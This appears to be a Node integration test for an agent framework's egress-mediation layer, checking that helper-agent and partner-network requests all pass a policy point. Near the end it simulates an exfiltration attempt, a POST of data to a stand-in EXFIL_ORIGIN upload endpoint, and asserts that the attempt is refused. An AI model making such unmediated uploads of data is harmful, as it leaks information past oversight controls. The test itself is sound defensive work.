// IT-CHOKE-01 — complete mediation: requests on both the intra-network (`kind: "agent"`) and
// the cross-origin (`kind: "remote"`) paths pass through the policy point, and no alternate
// route inside the perimeter skips it (spec S2 / T-021; SEC-06, plan.md:218). Catalogue:
// IT-CHOKE-01 (plan.md:218, 342, 1976); MED-01, MED-02 (plan.md:453-454); [G8] (plan.md:1976).
//
// Offline in Node against the vendored, unmodified runtime with an injected fetch loader; the
// fixture network has one intra-network agent tool (`site_helper`) and one partner network tool
// (`peer_net`), and the scripted model calls both in one turn. No network, no dependency.
// Runner: node --test tests/integration/choke-01.test.mjs
import test from "node:test";
import assert from "node:assert/strict";

import {
  EXFIL_ORIGIN,
  FIELD_LABELS,
  HELPER_TOOL,
  LLM_ORIGIN,
  PEER_ORIGIN,
  PEER_TOOL,
  PUBLIC_FIELD,
  PUBLIC_VALUE,
  SITE,
  createFixture,
  rejectionOf,
} from "./helpers/mediation-harness.mjs";
import { installEnforcement } from "../../adapters/enforcement/index.js";

const SITE_DESTINATIONS = [
  { destinationOrigin: SITE, action: "resolve-top", purpose: "compose" },
  { destinationOrigin: LLM_ORIGIN, action: "infer", purpose: "compose" },
];

test("IT-CHOKE-01 both the intra-network agent path and the cross-origin remote path pass the policy point", async () => {
  const fixture = createFixture({
    frontSteps: [
      { tool: HELPER_TOOL, arguments: { request: "help locally" } },
      { tool: PEER_TOOL, arguments: { request: "hello peer" } },
      { final: true },
    ],
  });
  const realFetch = globalThis.fetch;
  globalThis.fetch = fixture.loader;
  let controller = null;
  try {
    const engine = fixture.createEngine();
    controller = installEnforcement(engine, {
      manifest: fixture.manifest,
      intentId: "intent-choke-01",
      fieldLabels: FIELD_LABELS,
      destinations: SITE_DESTINATIONS,
    });

    const result = await engine.runTurn("use the helper and then the partner", {
      slyData: { [PUBLIC_FIELD]: PUBLIC_VALUE },
    });

    // Both tool paths executed in the turn: the intra-network agent (kind "agent") and the
    // cross-origin partner network (kind "remote").
    const toolSpans = engine.trace.events.filter((event) => event.phase === "start" && event.kind === "tool");
    assert.deepEqual(
      toolSpans.map((event) => [event.tool, event.toolKind]),
      [
        [HELPER_TOOL, "agent"],
        [PEER_TOOL, "remote network"],
      ],
    );
    assert.match(result.text, /^final: /);

    // Every request that left the engine — on either path — is attributed to a mediated intent,
    // in the order the network log recorded it. No request escaped the policy point.
    assert.ok(fixture.networkLog.length > 0);
    assert.deepEqual(
      fixture.networkLog.map((entry) => [entry.url, entry.method]),
      controller.attributions.map((entry) => [entry.url, entry.method]),
    );
    for (const attribution of controller.attributions) {
      assert.equal(attribution.decision, "allow");
      assert.equal(attribution.reasonCode, "policy-allow");
      assert.ok(typeof attribution.intentId === "string" && attribution.intentId.length > 0);
    }

    // Cross-origin path: every peer request carries the intent the policy point opened at
    // engine.resolveRemote for that destination.
    const peerAttributions = controller.attributions.filter((entry) => entry.destinationOrigin === PEER_ORIGIN);
    assert.ok(peerAttributions.length > 0);
    for (const attribution of peerAttributions) {
      assert.equal(attribution.intentId, "intent-choke-01:resolve-remote:http://localhost:8192");
    }
    assert.deepEqual(
      controller
        .intents()
        .map((intent) => [intent.destinationOrigin, intent.action, intent.intentId]),
      [
        [SITE, "resolve-top", "intent-choke-01"],
        [LLM_ORIGIN, "infer", "intent-choke-01"],
        [PEER_ORIGIN, "resolve-remote", "intent-choke-01:resolve-remote:http://localhost:8192"],
      ],
    );

    // Intra-network path: the local helper agent makes no unmediated egress of its own; its
    // inference request is attributed to the turn's mediated inference intent, like the front
    // agent's own steps.
    const llmAttributions = controller.attributions.filter((entry) => entry.destinationOrigin === LLM_ORIGIN);
    assert.ok(llmAttributions.length >= 4, "front step, helper agent, peer agent and final step");
    for (const attribution of llmAttributions) {
      assert.equal(attribution.intentId, "intent-choke-01");
    }

    // Nothing on either mediated path was refused.
    assert.deepEqual(controller.receipts, []);

    // No alternate route inside the perimeter: an undeclared egress is refused with zero fetches.
    const egressError = await rejectionOf(
      globalThis.fetch(EXFIL_ORIGIN + "/upload", { method: "POST", body: "{}" }),
    );
    assert.ok(egressError);
    assert.equal(egressError.reasonCode, "mediation-unattributed-request");
    assert.deepEqual(fixture.urlsFor(EXFIL_ORIGIN), []);
    assert.deepEqual(controller.receipts, [
      {
        kind: "request-refused",
        decision: "deny",
        reasonCode: "mediation-unattributed-request",
        labelsInvolved: [],
        intentId: "",
        operation: "fetch",
        destinationOrigin: EXFIL_ORIGIN,
        url: EXFIL_ORIGIN + "/upload",
        method: "POST",
      },
    ]);
  } finally {
    controller?.uninstall();
    globalThis.fetch = realFetch;
  }
});
